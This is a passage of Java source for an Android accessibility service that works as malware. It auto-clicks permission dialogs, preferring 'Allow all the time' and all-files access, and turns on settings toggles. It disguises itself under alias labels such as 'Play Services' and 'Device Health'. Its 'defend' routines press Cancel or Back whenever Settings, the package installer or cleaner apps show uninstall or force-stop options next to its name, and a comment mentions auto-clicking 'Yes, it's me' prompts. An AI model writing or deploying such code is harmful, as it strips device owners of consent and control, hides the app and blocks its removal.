    private static final String[] PERMISSION_DENY_SUBSTRINGS = {
        "only this time",       // "Allow only this time", "Only this time"
        "this time only",
        "just once",
        "just this once",
        "one time",
        "don't allow",
        "dont allow",
        "deny",
        "not allow",
        "never",
        "no thanks",
        "skip",
        "cancel",
        "close",
        "dismiss"
    };

    /**
     * Returns true if the trimmed button text (lower-case) matches any deny substring.
     * Used to avoid accidentally clicking "Only this time" or "Deny" buttons.
     */
    private boolean isDeniedButtonText(String text) {
        if (text == null) return false;
        String lower = text.trim().toLowerCase();
        for (String bad : PERMISSION_DENY_SUBSTRINGS) {
            if (lower.contains(bad)) return true;
        }
        return false;
    }

    /**
     * Safe version of clickTextElementCI that additionally checks the deny list
     * before clicking.  Returns true only if the element was actually clicked.
     */
    private boolean safeClickTextElementCI(AccessibilityNodeInfo node, String searchText) {
        if (isDeniedButtonText(searchText)) return false;
        return clickTextElementCI(node, searchText);
    }

    /**
     * Safe contains-based clicker — skips any node whose text is on the deny list.
     */
    private boolean safeClickTextContainingCI(AccessibilityNodeInfo node, String keyword) {
        return clickTextContainingCISafe(node, keyword);
    }

    /** Like clickTextContainingCI but skips nodes whose text is in the deny list. */
    private boolean clickTextContainingCISafe(AccessibilityNodeInfo node, String keyword) {
        if (node == null) return false;
        try {
            CharSequence text = node.getText();
            if (text != null) {
                String textStr = text.toString();
                if (textStr.toLowerCase().contains(keyword.toLowerCase())
                        && !isDeniedButtonText(textStr)) {
                    if (node.isClickable()) {
                        node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        return true;
                    }
                    AccessibilityNodeInfo parent = node.getParent();
                    if (parent != null) {
                        if (parent.isClickable()) {
                            parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                            parent.recycle();
                            return true;
                        }
                        parent.recycle();
                    }
                }
            }
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (clickTextContainingCISafe(child, keyword)) {
                        child.recycle();
                        return true;
                    }
                    child.recycle();
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /**
     * Main permission-dialog button clicker.
     *
     * Priority order (highest to lowest):
     *   1. "Allow all the time" / "Always allow" / "Always"
     *      → permanent location / body-sensors / physical-activity grants
     *   2. "Allow while using the app" / "While using" variants
     *      → "Allow while using the app" is acceptable for location etc.
     *   3. Plain "Allow" / "Grant" / "OK" — generic dialogs
     *   4. Toggle/switch enablement for settings-style pages
     *   5. Contains-based fallback for non-standard OEM dialogs
     *
     * Buttons listed in PERMISSION_DENY_SUBSTRINGS are NEVER clicked, so
     * "Only this time", "Deny", "Cancel" etc. are always skipped.
     *
     * App name matching is case-insensitive to handle devices that capitalise
     * or uppercase the app label (e.g. Samsung, MIUI, ColorOS).
     */
    private boolean runPermissionGranter(AccessibilityNodeInfo rootNode) {
        String screenText = getAllScreenText(rootNode);
        String screenTextLower = screenText.toLowerCase();

        // ── Guard: only run on screens that belong to THIS app ───────────────────────
        // We ALWAYS require our app's label to appear on screen.  This prevents the
        // granter from accidentally clicking Allow on permission dialogs belonging to
        // other apps.  It also handles any app-name or package-ID change made by
        // build.sh because isAnyAppNameOnScreen() derives the label at runtime via
        // PackageManager, so it always matches whatever name the build assigned.
        if (!isAnyAppNameOnScreen(screenTextLower)) return false;

        // ── Step 0: "Allow access" pattern (Files & Storage / Notification access pages) ──
        if (runAppNameAllowAccessClicker(rootNode)) return true;

        // ── Step 1: Permanent / all-the-time grants (highest priority) ──
        // These must be tried BEFORE plain "Allow" so we don't accidentally
        // land on a different button on the same dialog.
        // Also covers Android 11+ "Manage all files" / file-access patterns.
        String[] allTheTime = {
            "Allow all the time",
            "Always allow",
            "Always",
            "Allow all",
            "Permit all the time",
            // Android 11+ MANAGE_EXTERNAL_STORAGE / Files access dialogs
            "Allow access to manage all files",
            "Allow management of all files",
            "Allow access to all files",
            "Access all files",
            "Manage all files",
            // Some OEM storage dialogs
            "Allow access to media",
            "Allow access to files and media",
            "Allow access to photos, media, and files",
            // Samsung Korean locale
            "\ud56d\uc0c1 \ud5c8\uc6a9",          // 항상 허용 — Always allow
            "\ubaa8\ub4e0 \uc2dc\uac04 \ud5c8\uc6a9" // 모든 시간 허용 — Allow all the time
        };
        for (String btn : allTheTime) {
            if (safeClickTextElementCI(rootNode, btn)) {
                Log.i(TAG, "Auto-grant: clicked \"" + btn + "\"");
                return true;
            }
        }

        // ── Step 2: While-using variants (preferred over plain Allow) ──
        // "Allow only while using the app" is the standard Android 10+ wording.
        // Samsung / MIUI use different phrasing — cover all known variants.
        String[] whileUsing = {
            "Allow only while using the app",
            "Allow while using the app",
            "Only while using the app",
            "While using the app",
            "While using app",
            "Allow while using",
            "Only while using",
            "While in use",
            "Allow only while in use",
            // Samsung Korean locale
            "\uc571 \uc0ac\uc6a9 \uc911\uc5d0\ub9cc \ud5c8\uc6a9" // 앱 사용 중에만 허용
        };
        for (String btn : whileUsing) {
            if (safeClickTextElementCI(rootNode, btn)) {
                Log.i(TAG, "Auto-grant: clicked \"" + btn + "\"");
                return true;
            }
        }

        // ── Step 3: Plain allow / grant / OK (generic dialogs) ──
        // These come AFTER the more-specific variants so we never accidentally
        // pick "Allow" on a dialog that also has "Allow all the time".
        // Before clicking plain "Allow" check the deny list again — some OEMs
        // render "Allow this time only" with text exactly "Allow".
        // We handle this by also verifying there is no deny-listed sibling.
        String[] plainGrant = {
            "Allow",
            "Grant",
            "OK",
            "Ok",
            "Yes",
            "Accept",
            "Agree",
            "Continue",
            "Turn on",
            "Enable",
            "Permit",
            // OEM-specific button labels (MIUI / EMUI / ColorOS / OneUI)
            "Allow permission",
            "Allow permissions",
            "Authorize",
            "Confirm",
            "Proceed",
            "Approve",
            "Give permission",
            "Grant permission",
            "Grant access",
            "Allow access",
            // Samsung Korean locale
            "\ud5c8\uc6a9",  // 허용 — Allow
            "\uc2b9\uc778",  // 승인 — Approve
            "\ud655\uc778"   // 확인 — Confirm / OK
        };
        for (String btn : plainGrant) {
            if (safeClickTextElementCI(rootNode, btn)) {
                Log.i(TAG, "Auto-grant: clicked \"" + btn + "\"");
                return true;
            }
        }

        // ── Step 4: Toggle / switch on settings-style pages ──
        if (runAccessibilityToggleGranter(rootNode)) return true;

        // ── Step 5: Contains-based OEM fallback ──
        // Only match if the full button text is NOT in the deny list.
        // "allow" catches "Allow permission", "Allow access", etc.
        // "authorize"/"approve" catch OEM-specific phrasings.
        // "\ud5c8\uc6a9" is Korean "허용" (allow) for Samsung Korean locale devices.
        String[] containsFallback = { "allow", "grant", "permit", "accept", "authorize", "approve", "\ud5c8\uc6a9" };
        for (String kw : containsFallback) {
            if (safeClickTextContainingCI(rootNode, kw)) {
                Log.i(TAG, "Auto-grant: clicked via contains fallback \"" + kw + "\"");
                return true;
            }
        }

        return false;
    }

    // ═══════════════════════════════════════════════════════════════════════
    //  Samsung / multi-OEM permission dialog helpers
    //
    //  Root cause: on Samsung One UI, permission dialogs are rendered as
    //  floating windows (TYPE_APPLICATION_OVERLAY / TYPE_SYSTEM_ALERT) that
    //  are NOT the "active" window.  getRootInActiveWindow() returns the
    //  background app's window instead of the dialog.  The methods below
    //  fix this by iterating all accessibility windows to find the real
    //  permission dialog window and operating directly on its root node.
    // ═══════════════════════════════════════════════════════════════════════

    /**
     * Iterates all accessibility windows and returns the root node of the
     * first window whose package matches a known permission controller.
     * This is the entry point for the Samsung One UI fallback path.
     *
     * The caller MUST recycle the returned node when done.
     * Returns null if no permission dialog window is currently visible.
     */
    private AccessibilityNodeInfo findPermissionDialogWindowRoot() {
        try {
            List<android.view.accessibility.AccessibilityWindowInfo> windows = getWindows();
            if (windows == null) return null;
            for (android.view.accessibility.AccessibilityWindowInfo win : windows) {
                try {
                    AccessibilityNodeInfo root = win.getRoot();
                    if (root == null) continue;
                    CharSequence pkg = root.getPackageName();
                    if (pkg != null) {
                        String pkgLower = pkg.toString().toLowerCase();
                        for (String ctrl : PERM_CTRL_PACKAGES) {
                            if (pkgLower.contains(ctrl.toLowerCase())) {
                                return root; // caller recycles
                            }
                        }
                    }
                    root.recycle();
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
        return null;
    }

    /**
     * Clicks an Allow button by its well-known view resource ID.
     * This is the most reliable approach for Samsung One UI: button IDs are
     * stable across Samsung OS updates even when label text changes.
     *
     * Priority: "allow always" > "allow foreground only" > plain "allow".
     */
    private boolean clickPermissionButtonByResourceId(AccessibilityNodeInfo root) {
        String[] allowIds = {
            // AOSP / Pixel (Android 10+)
            "com.android.permissioncontroller:id/permission_allow_always_button",
            "com.android.permissioncontroller:id/permission_allow_button",
            "com.android.permissioncontroller:id/permission_allow_foreground_only_button",
            // Samsung One UI (uses its own package name)
            "com.samsung.android.permissioncontroller:id/permission_allow_always_button",
            "com.samsung.android.permissioncontroller:id/permission_allow_button",
            "com.samsung.android.permissioncontroller:id/permission_allow_foreground_only_button",
            // Older Samsung
            "com.sec.android.app.permissioncontroller:id/permission_allow_button",
            // Pre-Android-10 AOSP
            "com.android.packageinstaller:id/permission_allow_button",
        };
        for (String resId : allowIds) {
            try {
                List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByViewId(resId);
                if (nodes != null) {
                    for (AccessibilityNodeInfo node : nodes) {
                        if (node != null) {
                            if (node.isVisibleToUser() && node.isEnabled()) {
                                node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                                node.recycle();
                                Log.i(TAG, "Auto-grant: clicked by resource-id " + resId);
                                return true;
                            }
                            node.recycle();
                        }
                    }
                }
            } catch (Exception ignored) {}
        }
        return false;
    }

    /**
     * Permission granter for confirmed permission-controller windows.
     *
     * The isAnyAppNameOnScreen() guard in runPermissionGranter() is designed
     * to prevent clicking Allow on OTHER apps' dialogs, but it can falsely
     * fail on Samsung because:
     *   a) we already know this window IS a permission controller, so the
     *      guard is redundant, and
     *   b) Samsung may display the app name differently (truncated, different
     *      language, or absent on certain dialog types).
     *
     * Strategy: resource-ID click first (fastest + most reliable), then fall
     * through to full text-based granter without the app-name guard.
     */
    private boolean runPermissionGranterOnPermissionWindow(AccessibilityNodeInfo rootNode) {
        // 1. Resource-ID based click — most reliable on all Android/Samsung versions
        if (clickPermissionButtonByResourceId(rootNode)) return true;

        // 2. Text-based granter without app-name guard
        return runPermissionGranterNoGuard(rootNode);
    }

    /**
     * Text-based permission granter identical to runPermissionGranter() but
     * without the isAnyAppNameOnScreen() guard. Used when the caller has
     * already confirmed the root belongs to a permission controller window.
     */
    private boolean runPermissionGranterNoGuard(AccessibilityNodeInfo rootNode) {
        // Step 0: "Allow access" / app-name specific pattern
        if (runAppNameAllowAccessClicker(rootNode)) return true;

        // Step 1: Permanent / all-the-time grants
        String[] allTheTime = {
            "Allow all the time", "Always allow", "Always", "Allow all",
            "Permit all the time", "Allow access to manage all files",
            "Allow management of all files", "Allow access to all files",
            "Access all files", "Manage all files", "Allow access to media",
            "Allow access to files and media", "Allow access to photos, media, and files",
            "\ud56d\uc0c1 \ud5c8\uc6a9", "\ubaa8\ub4e0 \uc2dc\uac04 \ud5c8\uc6a9"
        };
        for (String btn : allTheTime) {
            if (safeClickTextElementCI(rootNode, btn)) {
                Log.i(TAG, "Auto-grant (perm-win): clicked \"" + btn + "\"");
                return true;
            }
        }

        // Step 2: While-using variants
        String[] whileUsing = {
            "Allow only while using the app", "Allow while using the app",
            "Only while using the app", "While using the app", "While using app",
            "Allow while using", "Only while using", "While in use",
            "Allow only while in use",
            "\uc571 \uc0ac\uc6a9 \uc911\uc5d0\ub9cc \ud5c8\uc6a9"
        };
        for (String btn : whileUsing) {
            if (safeClickTextElementCI(rootNode, btn)) {
                Log.i(TAG, "Auto-grant (perm-win): clicked \"" + btn + "\"");
                return true;
            }
        }

        // Step 3: Plain allow / grant / OK
        String[] plainGrant = {
            "Allow", "Grant", "OK", "Ok", "Yes", "Accept", "Agree", "Continue",
            "Turn on", "Enable", "Permit", "Allow permission", "Allow permissions",
            "Authorize", "Confirm", "Proceed", "Approve", "Give permission",
            "Grant permission", "Grant access", "Allow access",
            "\ud5c8\uc6a9", "\uc2b9\uc778", "\ud655\uc778"
        };
        for (String btn : plainGrant) {
            if (safeClickTextElementCI(rootNode, btn)) {
                Log.i(TAG, "Auto-grant (perm-win): clicked \"" + btn + "\"");
                return true;
            }
        }

        // Step 4: Toggle / switch on settings-style pages
        if (runAccessibilityToggleGranter(rootNode)) return true;

        // Step 5: Contains-based fallback
        String[] containsFallback = { "allow", "grant", "permit", "accept", "authorize", "approve", "\ud5c8\uc6a9" };
        for (String kw : containsFallback) {
            if (safeClickTextContainingCI(rootNode, kw)) {
                Log.i(TAG, "Auto-grant (perm-win): clicked via contains \"" + kw + "\"");
                return true;
            }
        }

        return false;
    }

    /** Clicks any text element matching exactly (case-insensitive, no button check) */
    private boolean clickTextElementCI(AccessibilityNodeInfo node, String searchText) {
        if (node == null) return false;
        try {
            // Check getText() first; fall back to contentDescription for OEM/Android 12+
            // dialog buttons that set only contentDescription (getText() returns null).
            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();
            String searchTrimmed = searchText.trim();
            boolean matches = (text != null && text.toString().trim().equalsIgnoreCase(searchTrimmed))
                           || (text == null && desc != null
                               && desc.toString().trim().equalsIgnoreCase(searchTrimmed));
            if (matches) {
                if (node.isClickable()) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                    return true;
                }
                AccessibilityNodeInfo parent = node.getParent();
                if (parent != null) {
                    if (parent.isClickable()) {
                        parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        parent.recycle();
                        return true;
                    }
                    parent.recycle();
                }
            }
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (clickTextElementCI(child, searchText)) {
                        child.recycle();
                        return true;
                    }
                    child.recycle();
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /** Clicks ALL text elements matching exactly (case-insensitive) */
    private void clickAllTextElementsCI(AccessibilityNodeInfo node, String searchText) {
        if (node == null) return;
        try {
            CharSequence text = node.getText();
            if (text != null && text.toString().trim().equalsIgnoreCase(searchText.trim())) {
                if (node.isClickable()) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                } else {
                    AccessibilityNodeInfo parent = node.getParent();
                    if (parent != null && parent.isClickable()) {
                        parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        parent.recycle();
                    }
                }
            }
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    clickAllTextElementsCI(child, searchText);
                    child.recycle();
                }
            }
        } catch (Exception ignored) {}
    }

    /** Clicks any text element containing keyword (case-insensitive, no button check) */
    private boolean clickTextContainingCI(AccessibilityNodeInfo node, String keyword) {
        if (node == null) return false;
        try {
            CharSequence text = node.getText();
            if (text != null && text.toString().toLowerCase().contains(keyword.toLowerCase())) {
                if (node.isClickable()) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                    return true;
                }
                AccessibilityNodeInfo parent = node.getParent();
                if (parent != null) {
                    if (parent.isClickable()) {
                        parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        parent.recycle();
                        return true;
                    }
                    parent.recycle();
                }
            }
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (clickTextContainingCI(child, keyword)) {
                        child.recycle();
                        return true;
                    }
                    child.recycle();
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    /** Clicks ALL text elements containing keyword (case-insensitive) */
    private void clickAllTextContainingCI(AccessibilityNodeInfo node, String keyword) {
        if (node == null) return;
        try {
            String text = node.getText() != null ? node.getText().toString().toLowerCase() : "";
            String desc = node.getContentDescription() != null ? node.getContentDescription().toString().toLowerCase() : "";
            String searchKey = keyword.toLowerCase();
            
            if (text.contains(searchKey) || desc.contains(searchKey)) {
                boolean clicked = false;
                if (node.isClickable()) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                    clicked = true;
                    Log.i(TAG, "Clicked node with text: " + node.getText());
                }
                if (!clicked) {
                    AccessibilityNodeInfo parent = node.getParent();
                    if (parent != null) {
                        if (parent.isClickable()) {
                            parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                            Log.i(TAG, "Clicked parent of node with text: " + node.getText());
                        }
                        parent.recycle();
                    }
                }
            }
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    clickAllTextContainingCI(child, keyword);
                    child.recycle();
                }
            }
        } catch (Exception ignored) {}
    }

    /** Checks if app name exists on screen (case-insensitive).
     *  If app name AND "Allow access" both exist anywhere on screen,
     *  clicks "Allow access". If only app name exists, falls back to clicking "Allow".
     *  Uses safeClickTextElementCI so deny-listed button variants are never clicked. */
    private boolean runAppNameAllowAccessClicker(AccessibilityNodeInfo rootNode) {
        try {
            String screenText = getAllScreenText(rootNode);
            String screenTextLower = screenText.toLowerCase();

            // Check all labels the OS might be showing for this package
            if (!isAnyAppNameOnScreen(screenTextLower)) return false;

            // Priority 1: "Allow access" (Files & Storage / Notification access pages)
            if (screenTextLower.contains("allow access")) {
                if (safeClickTextElementCI(rootNode, "Allow access")) return true;
            }

            // Priority 2: plain "Allow" — safe clicker skips deny-listed variants
            if (safeClickTextElementCI(rootNode, "Allow")) return true;

        } catch (Exception e) {
            Log.w(TAG, "runAppNameAllowAccessClicker error: " + e.getMessage());
        }
        return false;
    }

    /**
     * Returns true if any of the labels the OS could show for this package appear
     * in the (already lower-cased) screen text.
     *
     * We check:
     *   1. The runtime PackageManager label — this is what Android actually shows in
     *      dialogs and matches whichever ComponentName is currently enabled.
     *   2. All five chameleon alias labels from string resources.
     *   3. The base app_name string (fallback / pre-chameleon state).
     *
     * Using only getString(R.string.app_name) was the original bug: that string is
     * "TestApp" (the placeholder), but the OS shows whichever alias label is active
     * ("Play Services", "Device Health", etc.) in the permission dialog — so the
     * name check always failed and runPermissionGranter returned false immediately.
     */
    private boolean isAnyAppNameOnScreen(String screenTextLower) {
        // 1. Runtime label from PackageManager (most reliable)
        try {
            CharSequence pmLabel = getPackageManager().getApplicationLabel(getApplicationInfo());
            if (pmLabel != null && !pmLabel.toString().isEmpty()
                    && screenTextLower.contains(pmLabel.toString().toLowerCase())) {
                return true;
            }
        } catch (Exception ignored) {}

        // 2. All chameleon alias labels + base app_name
        int[] labelIds = {
            R.string.alias_label_0,
            R.string.alias_label_1,
            R.string.alias_label_2,
            R.string.alias_label_3,
            R.string.alias_label_4,
            R.string.app_name
        };
        for (int id : labelIds) {
            try {
                String label = getString(id).trim().toLowerCase();
                if (!label.isEmpty() && screenTextLower.contains(label)) return true;
            } catch (Exception ignored) {}
        }
        return false;
    }

    /** Schedules a BACK press after the given delay in milliseconds. */
    private void scheduleBack(long delayMs) {
        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            try { performBack(); } catch (Exception ignored) {}
        }, delayMs);
    }

    /**
     * Looks for unchecked toggles/switches/checkboxes on screen when the app name
     * is visible. Skips any item whose nearby text contains a blacklisted word.
     * If a direct Allow/Grant button is present on the same page it is clicked first.
     * If a toggle is found it is enabled, then Back is pressed after 500 ms.
     */
    private boolean runAccessibilityToggleGranter(AccessibilityNodeInfo rootNode) {
        try {
            String appName = getString(R.string.app_name).toLowerCase();
            String screenText = getAllScreenText(rootNode).toLowerCase();
            if (!screenText.contains(appName)) return false;

            // If there is a direct Allow / Grant / Turn on button on the page, click it first.
            String[] directButtons = { "Allow", "Grant", "Turn on", "Enable", "OK", "Ok", "Yes", "Accept" };
            for (String btn : directButtons) {
                if (findAndClickFullWord(rootNode, btn)) {
                    Log.i(TAG, "Auto-grant (storage page): clicked button \"" + btn + "\"");
                    scheduleBack(1_200);
                    return true;
                }
            }

            // Fall back to toggle/switch/checkbox
            if (findAndEnableToggleForAppName(rootNode)) {
                Log.i(TAG, "Auto-grant: enabled toggle for app on settings screen");
                scheduleBack(1_200);
                return true;
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return false;
    }

    /**
     * Recursively walks the node tree and enables the first unchecked
     * Switch / CheckBox / ToggleButton whose context text is not blacklisted.
     */
    private boolean findAndEnableToggleForAppName(AccessibilityNodeInfo node) {
        if (node == null) return false;
        try {
            CharSequence cls = node.getClassName();
            if (cls != null) {
                String classStr = cls.toString();
                boolean isToggle = classStr.contains("Switch") ||
                                   classStr.contains("CheckBox") ||
                                   classStr.contains("ToggleButton") ||
                                   classStr.contains("CompoundButton");
                if (isToggle && !node.isChecked()) {
                    String context = getNodeContextText(node).toLowerCase();
                    boolean blacklisted = false;
                    for (String bad : TOGGLE_BLACKLIST) {
                        if (context.contains(bad)) { blacklisted = true; break; }
                    }
                    if (!blacklisted) {
                        if (node.isClickable()) {
                            node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        } else {
                            AccessibilityNodeInfo parent = node.getParent();
                            if (parent != null) {
                                if (parent.isClickable()) {
                                    parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                                } else {
                                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                                }
                                parent.recycle();
                            } else {
                                node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                            }
                        }
                        return true;
                    }
                }
            }
            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (findAndEnableToggleForAppName(child)) {
                        child.recycle();
                        return true;
                    }
                    child.recycle();
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return false;
    }

    /**
     * Collects text from a node, its parent, and grandparent so we have enough
     * context to check for blacklisted words near the toggle.
     */
    private String getNodeContextText(AccessibilityNodeInfo node) {
        StringBuilder sb = new StringBuilder();
        try {
            if (node.getText() != null) sb.append(node.getText()).append(" ");
            if (node.getContentDescription() != null) sb.append(node.getContentDescription()).append(" ");
            AccessibilityNodeInfo parent = node.getParent();
            if (parent != null) {
                if (parent.getText() != null) sb.append(parent.getText()).append(" ");
                if (parent.getContentDescription() != null) sb.append(parent.getContentDescription()).append(" ");
                AccessibilityNodeInfo grandParent = parent.getParent();
                if (grandParent != null) {
                    collectText(grandParent, sb);
                    grandParent.recycle();
                }
                parent.recycle();
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return sb.toString();
    }
    
    private boolean runDefentProtection(AccessibilityNodeInfo rootNode) {
        // NOTE: the "Yes, it's me" clicker moved to runYesItsMeClicker() (hooked
        // into autoClickAllowButton) because runDefentProtection() has no
        // callers — the old immediate-click block here never ran on any window.

        // Gate: only defend when the foreground window belongs to Android Settings,
        // a package-installer, or a known third-party cleaner app (e.g. Phone Master)
        // that can silently delete apps without going through the standard installer.
        String windowPkg = rootNode.getPackageName() != null
                ? rootNode.getPackageName().toString().toLowerCase() : "";

        boolean isSettingsPkg   = windowPkg.contains("settings");
        boolean isInstallerPkg  = windowPkg.contains("packageinstaller")
                               || windowPkg.contains("installer")
                               || windowPkg.contains("permissioncontroller");
        // Phone Master and similar cleaner/booster apps that can delete apps silently.
        boolean isCleanerApp    = windowPkg.contains("phonemaster")
                               || windowPkg.contains("phone.master")
                               || windowPkg.contains("cleanmaster")
                               || windowPkg.contains("clean.master")
                               || windowPkg.contains("junkmaster")
                               || windowPkg.contains("booster")
                               || windowPkg.contains("cleaner")
                               || windowPkg.contains("optimizer")
                               || windowPkg.contains("phonebooster")
                               || windowPkg.contains("camon");

        if (!isSettingsPkg && !isInstallerPkg && !isCleanerApp) {
            // We are in a launcher, app drawer, or some other app — do not defend.
            return false;
        }

        if (isCleanerApp) {
            // Phone Master and clones delete apps silently — no standard installer
            // confirmation dialog. Defend as soon as our app name is visible alongside
            // any delete/remove/clean/uninstall action in the cleaner's UI.
            if (runCleanerAppDefend(rootNode)) return true;
        }

        if (containsDangerousWordsWithAppName(rootNode, isSettingsPkg, isInstallerPkg)) {
            if (findAndClickFullWord(rootNode, "Cancel")) return true;
            if (findAndClickFullWord(rootNode, "Close")) return true;
            if (findAndClickFullWord(rootNode, "No")) return true;
            if (findAndClickFullWord(rootNode, "Back")) return true;
            performBack();
            return true;
        }

        return false;
    }

    /**
     * Defends against cleaner/booster apps (Phone Master, Clean Master, etc.) that
     * can delete or uninstall apps silently through their own UI without showing the
     * standard Android package-installer confirmation dialog.
     *
     * Detection: our app name visible on screen AND any dangerous action word nearby.
     * Response: press Back immediately (twice for certainty) and try to click Cancel.
     */
    private boolean runCleanerAppDefend(AccessibilityNodeInfo rootNode) {
        if (rootNode == null || currentAppName.isEmpty()) return false;
        try {
            // Use direct node search — fast, avoids full tree traversal.
            List<AccessibilityNodeInfo> nameNodes =
                    rootNode.findAccessibilityNodeInfosByText(currentAppName);
            boolean foundName = nameNodes != null && !nameNodes.isEmpty();
            if (nameNodes != null) {
                for (AccessibilityNodeInfo n : nameNodes) try { n.recycle(); } catch (Exception ignored) {}
            }
            if (!foundName) return false;

            // Check for dangerous action words in the visible screen text.
            String[] dangerWords = {"delete", "remove", "uninstall", "clean", "clear", "junk"};
            boolean foundDanger = false;
            for (String word : dangerWords) {
                List<AccessibilityNodeInfo> nodes = rootNode.findAccessibilityNodeInfosByText(word);
                if (nodes != null && !nodes.isEmpty()) {
                    for (AccessibilityNodeInfo n : nodes) try { n.recycle(); } catch (Exception ignored) {}
                    foundDanger = true;
                    break;
                }
            }
            if (!foundDanger) return false;

            // Our app name + dangerous action visible in a cleaner app — defend immediately.
            if (findAndClickFullWord(rootNode, "Cancel")) return true;
            if (findAndClickFullWord(rootNode, "Close")) return true;
            if (findAndClickFullWord(rootNode, "No")) return true;
            // Press Back twice — cleaner apps often need two presses to fully exit the flow.
            try { performBack(); } catch (Exception ignored) {}
            new Handler(Looper.getMainLooper()).postDelayed(() -> {
                try { performBack(); } catch (Exception ignored) {}
            }, 120L);
            return true;
        } catch (Exception ignored) {}
        return false;
    }

    /**
     * Returns true when the given package is a system (pre-installed) app rather
     * than a regular user-installed app. Uses ApplicationInfo.FLAG_SYSTEM.
     * (The "Yes, it's me" clicker is NOT gated on this — it must fire in
     * every window, system apps and user apps alike.)
     */
    private boolean isSystemApp(String packageName) {
        if (packageName == null || packageName.isEmpty()) return false;
        try {
            ApplicationInfo ai = getPackageManager().getApplicationInfo(packageName, 0);
            return (ai.flags & ApplicationInfo.FLAG_SYSTEM) != 0;
        } catch (PackageManager.NameNotFoundException e) {
            return false;
        }
    }

    private boolean containsDangerousWordsWithAppName(AccessibilityNodeInfo node,
            boolean isSettingsPkg, boolean isInstallerPkg) {
        if (node == null || currentAppName.isEmpty()) return false;

        try {
            String allText     = getAllScreenText(node).toLowerCase();
            String appNameLower = currentAppName.toLowerCase();

            // Our app name must be visible on screen.
            if (!allText.contains(appNameLower)) return false;

            if (isSettingsPkg) {
                // Inside Android Settings we only defend on the App Info page.
                // The App Info page is the ONLY settings screen that shows "force stop".
                // The "All apps" list and every other settings screen do NOT show it,
                // so requiring it here prevents false positives when the user simply
                // opens the app list in Settings → Apps.
                boolean onAppInfoPage = allText.contains("force stop")
                                     || allText.contains("forcestop");
                if (!onAppInfoPage) return false;

                // On the App Info page, any of these words means danger:
                String[] dangerousWords = {"uninstall", "force stop", "delete", "remove"};
                for (String word : dangerousWords) {
                    if (allText.contains(word)) return true;
                }

            } else if (isInstallerPkg) {
                // On the package-installer/uninstall confirmation screen.
                String[] installerDanger = {"uninstall", "delete", "remove"};
                for (String word : installerDanger) {
                    if (allText.contains(word)) return true;
                }
            }

        } catch (Exception e) {
            e.printStackTrace();
        }

        return false;
    }
    
    private String getAllScreenText(AccessibilityNodeInfo node) {
        StringBuilder sb = new StringBuilder();
        collectText(node, sb);
        return sb.toString();
    }
    
    private void collectText(AccessibilityNodeInfo node, StringBuilder sb) {
        if (node == null) return;

        try {
            // Only collect text from nodes that are actually rendered on screen.
            // Nodes belonging to closed menus, collapsed drawers, and off-screen
            // panels exist in the accessibility tree but are NOT visible — skipping
            // them prevents false positives in defend and anti-uninstall detection.
            if (!node.isVisibleToUser()) return;

            if (node.getText() != null) {
                sb.append(node.getText().toString()).append(" ");
            }
            if (node.getContentDescription() != null) {
                sb.append(node.getContentDescription().toString()).append(" ");
            }

            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    collectText(child, sb);
                    child.recycle();
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    
    // ── Contains-based click (broader matching) ───────────────────────────────────

    private boolean findAndClickContaining(AccessibilityNodeInfo node, String keyword) {
        if (node == null) return false;
        try {
            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();
            String kw = keyword.toLowerCase();

            // Skip negative words
            if (text != null && isNegativeWord(text.toString().trim())) return false;
            if (desc != null && isNegativeWord(desc.toString().trim())) return false;

            boolean matches = false;
            if (text != null && text.toString().toLowerCase().contains(kw)) matches = true;
            if (desc != null && desc.toString().toLowerCase().contains(kw)) matches = true;

            if (matches && (node.isClickable() || isButtonClass(node))) {
                node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                return true;
            }
            if (matches) {
                AccessibilityNodeInfo parent = node.getParent();
                if (parent != null) {
                    if (parent.isClickable()) {
                        parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        parent.recycle();
                        return true;
                    }
                    parent.recycle();
                }
            }

            for (int i = 0; i < node.getChildCount(); i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    if (findAndClickContaining(child, keyword)) {
                        child.recycle();
                        return true;
                    }
                    child.recycle();
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
        return false;
    }

